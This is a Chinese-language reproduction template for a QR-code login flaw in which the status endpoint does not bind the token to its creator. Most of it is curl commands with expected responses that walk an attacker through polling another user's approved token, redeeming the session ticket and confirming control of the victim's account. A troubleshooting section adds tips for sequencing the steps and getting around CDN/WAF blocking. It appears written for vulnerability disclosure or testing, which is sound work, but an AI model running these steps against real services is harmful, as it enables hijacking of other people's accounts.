# QR 扫码登录 status 未绑定 token 归属 → 会话抢先兑换（复现模板）

## 前置
- 目标可达（挂 CDN 时如需固定节点可用 `--resolve`，Host/SNI 保持域名）
- 一个受害者已登录会话（自有测试号即可）
- 一个 QR token（本实验由攻击方自建；实际利用需能拿到二维码内容/token：截图、Referer、日志、前端调试等）

## 步骤
1) 匿名创建 QR token（记下创建者 jar）
```bash
curl -sS -c creator.jar -b creator.jar -X POST 'https://<TARGET>/ajax/qr-login/token' \
  -H 'Content-Type: application/json' -d '{}'
# 200 {"token":"<QR_TOKEN>","tokenDataURI":"data:image/png;base64,..."}
```

2) 受害者登录会话取 loginUserToken（同时是客服跳转票据）
```bash
curl -sS -b victim.jar 'https://<TARGET>/ajax/token'
# 200 {"token":"<loginUserToken>"}
```

3) 受害者批准该 QR
```bash
curl -sS -b victim.jar -X POST "https://<TARGET>/ajax/qr-login/token/<QR_TOKEN>/approve" \
  -H 'Content-Type: application/json' -d '{"loginUserToken":"<loginUserToken>"}'
# 204 空体
```

4) 攻击者：全新 visitor_id、未登录、非创建者，直接读 status
```bash
curl -sS -c atk.jar -b atk.jar "https://<TARGET>/ajax/qr-login/token/<QR_TOKEN>/status"
# 200 {"status":"LOGIN_APPROVED","redirectURL":"/sso/<loginUserToken>?byQR=true"}
```

5) 兑换会话
```bash
curl -sS -c atk.jar -b atk.jar -D- 'https://<TARGET>/sso/<loginUserToken>?byQR=true'
# 307 Location: /  +  Set-Cookie: SessionId=<新会话>; Path=/; Secure; HttpOnly; SameSite=Lax
```

6) 证明已是受害者账号
```bash
curl -sS -b atk.jar 'https://<TARGET>/ajax/current-customer'
# 200 {"currentCustomer":{"customerId":"<受害者 customerId>","name":"<受害者>","type":"PLAYER",...}}
```

7) 创建者再轮询
```bash
curl -sS -b creator.jar "https://<TARGET>/ajax/qr-login/token/<QR_TOKEN>/status"
# 200 {"status":"INVALID","redirectURL":null}   ← 凭据已被第三方兑换
```

## 对照（关键判据）
在 approve 之前，用陌生 visitor（非创建者、未登录）读同一 status：
```
200 {"status":"PENDING"}   而不是 INVALID
```
说明 status 根本不校验 visitor_id 归属 —— 任何人拿到 token 都能轮询并在批准后取走 redirectURL。

## 常见失败原因
- 直接用创建者 jar 读 status：能拿到 redirectURL，但证明不了「第三方可抢」；必须用全新 visitor_id 复现。
- 先访问 /sso 再读 status：票据一次性，顺序错会得到 INVALID/null。
- token 过期或已被兑换 → status=INVALID；从第 1 步重来。
- CDN/WAF 按 IP 或 UA 拦截 → 直连或固定节点，确认不是拿到 HTML 挑战页。